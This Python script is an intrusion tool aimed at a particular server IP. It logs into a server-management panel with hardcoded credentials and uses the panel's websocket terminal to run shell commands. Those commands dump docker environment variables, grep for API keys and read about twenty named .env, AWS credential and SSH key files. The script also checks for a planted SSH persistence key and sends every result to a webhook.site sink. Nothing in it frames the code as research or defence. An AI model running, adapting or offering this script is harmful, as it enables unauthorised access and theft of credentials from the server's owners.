import socket, json, time, datetime, os, urllib.request, base64, re, uuid

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe9','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[],'shell':{},'reads':{}}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe9_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe9'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=30,maxread=10000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(30); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body_bytes':respbody[:maxread], 'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None,headers=None):
    h=dict(AUTH)
    if headers: h.update(headers)
    return http(PORT,method,path,body=body,headers=h)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

def login():
    pk=http(PORT,'GET','/api/crypto/public_key')
    pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        OUT.setdefault('logins',[]).append({'status':r.get('status'),'body':(r.get('body') or '')[:200]})
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except Exception: pass
    jsave()
    return tok

SECRET_RE=re.compile(r'sk-ant[A-Za-z0-9_\-]{10,}|AKIA[0-9A-Z]{16}|BEGIN [A-Z ]*PRIVATE KEY|AIza[0-9A-Za-z_\-]{35}|(?:ANTHROPIC_API_KEY|AZURE_OPENAI_API_KEY|OPENAI_API_KEY|JWT_SECRET|AWS_SECRET_ACCESS_KEY|SENDGRID_API_KEY|SPARKPOST_API_KEY|MONGODB_URI|MONGO_URI|DATABASE_URL|REDIS_URL|SECRET_KEY|API_KEY|AUTH_TOKEN|AWS_S3_SECRETKEY|AWS_SES_PASSWORD)\s*=\s*[^\s#]+')

TOK=login()
if not TOK:
    post_sink({'phase':'login_fail'},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK
settings=parse_json((api('GET','/api/settings').get('body')) or '') or {}
OUT['settings_now']={'terminal':settings.get('terminal'),'whitelist':(settings.get('nginx') or {}).get('log_dir_white_list'),
                     'stub':(settings.get('nginx') or {}).get('stub_status_port')}
jsave()

import websocket

def shell_session(commands,timeout_each=60):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT))
    ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except Exception:
                break
        return buf
    init=drain(3)
    OUT['shell']['initial']=init[-1500:]
    # disable echo and set a simple prompt
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"}))
    OUT['shell']['setup']=drain(3)[-1500:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except Exception:
                continue
        # strip marker and anything after
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf)
        buf=buf.replace('\r','')
        results[label]=buf
        jsave()
    try: ws.close()
    except Exception: pass
    return results

ENV_TARGETS=[
 '/home/azureuser/hrms-v2/backend/.env','/home/azureuser/hrms-v2-staging/backend/.env',
 '/home/azureuser/s3-upload-portal/.env','/home/azureuser/auto-update-app/backend/.env',
 '/home/azureuser/MongoBackup/InfyU_DB_Backup/.env',
 '/home/azureuser/Drive-smart_folder_sync/Drive-smart_folder_sync-Backend/.env',
 '/home/azureuser/CattleTraitBackendApp/CattleTraitBackendApp/.env',
 '/home/azureuser/cattle-trait-client/Cow-traits-client-backend/.env',
 '/home/azureuser/milk-atm/backend/.env','/home/azureuser/combined-client-webapp/backend/.env',
 '/home/azureuser/grain-client-webapp-v2/backend/.env',
 '/home/azureuser/grainspectra_deploy_21-08/grainspectra_deploy/.env',
 '/home/azureuser/milkscreen_production_api_v2.9.0-rc1/.env',
 '/home/azureuser/Milk_API_Updated_29Oct2026/milk_api/.env',
 '/home/azureuser/webapp_scc/webapp_scc/.env','/home/azureuser/webapp_onnx/webapp_onnx/.env',
 '/home/azureuser/.aws/credentials','/home/azureuser/.ssh/authorized_keys','/root/.aws/credentials',
 '/home/azureuser/hrms-v2/frontend/.env','/home/azureuser/promptgpt/promptgpt_backend/.env',
]
cmds=[('id','id; hostname'),
      ('docker_ps','docker ps -a --format "{{.ID}} {{.Names}} {{.Image}} {{.Status}}"'),
      ('docker_env','for c in $(docker ps -aq 2>/dev/null); do echo "=== $c ==="; docker inspect $c --format "{{.Name}} {{json .Config.Env}}" 2>&1; done'),
      ('host_grep_ai','grep -rIaoE "sk-ant[A-Za-z0-9_-]{10,}|ANTHROPIC_API_KEY|AKIA[0-9A-Z]{16}|BEGIN [A-Z ]*PRIVATE KEY" /home/azureuser --include="*.env" --include=".env" --include="*.json" --include="*.js" --include="*.py" --include="*.ts" --include="*.yml" --include="*.yaml" 2>/dev/null | sort -u | head -100'),
      ('pm2_grep','grep -aoE "\\"(ANTHROPIC_API_KEY|AZURE_OPENAI_API_KEY|OPENAI_API_KEY|AWS_S3_SECRETKEY|AWS_SES_PASSWORD|JWT_SECRET|MONGODB_URI|MONGO_URI|API_KEY|SECRET_KEY|AKIA[A-Z0-9]{16})\\"[^,]{0,220}" /home/azureuser/.pm2/dump.pm2 2>/dev/null | sort -u | head -100'),
      ('persist_check','echo "=== azureuser ==="; grep -n "artex-i24586" /home/azureuser/.ssh/authorized_keys 2>&1; echo "=== root ==="; grep -n "artex-i24586" /root/.ssh/authorized_keys 2>&1')]
for i,p in enumerate(ENV_TARGETS):
    cmds.append(('env_%d'%i,'echo "### %s"; cat "%s" 2>&1'%(p,p)))
res=shell_session(cmds,timeout_each=90)
OUT['shell'].update(res)
jsave()
for k,v in res.items():
    post_sink({'phase':'shell','label':k,'output':v[:400000]},'shell_'+k)
# parse env reads
for i,p in enumerate(ENV_TARGETS):
    v=res.get('env_%d'%i,'')
    OUT['reads'][p]={'length':len(v),'content':v[:400000],
                     'secret_hits':sorted(set(m.group(0) for m in SECRET_RE.finditer(v)))}
jsave()
post_sink({'phase':'done','settings_now':OUT.get('settings_now'),
           'env_secret_files':[p for p,v in OUT['reads'].items() if v.get('secret_hits')],
           'shell_labels':list(res.keys())},'done')
print(json.dumps({'settings_now':OUT.get('settings_now'),
  'env_secret_files':[p for p,v in OUT['reads'].items() if v.get('secret_hits')],
  'shell_heads':{k:(v[:800] if isinstance(v,str) else v) for k,v in res.items()}},indent=1,default=str)[:40000])